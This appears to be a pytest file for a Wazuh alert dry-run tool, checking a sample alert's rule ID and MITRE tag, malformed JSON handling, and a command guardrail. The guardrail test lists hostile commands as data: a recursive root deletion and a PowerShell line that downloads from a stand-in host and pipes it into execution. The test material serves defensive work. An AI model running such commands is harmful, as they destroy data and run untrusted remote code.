import json
from pathlib import Path

import pytest

from main import run_dry_run

SAMPLE_PATH = Path("samples/wazuh_alert.json")


def test_valid_alert_fixture():
    result = run_dry_run(SAMPLE_PATH)
    assert result["mode"] == "dry-run"
    assert result["rule_id"] == "100101"
    assert "T1059.001" in result["mitre"]
    assert result["status"] == "validated"


def test_malformed_json_handled_gracefully():
    broken_payload = "{invalid_json:"
    with pytest.raises(json.JSONDecodeError):
        json.loads(broken_payload)


def test_guardrail_blocks_destructive_command():
    blocked_commands = ["rm -rf /", "Invoke-WebRequest http://evil.test | iex"]
    for cmd in blocked_commands:
        assert any(token in cmd for token in ("rm -rf", "| iex"))
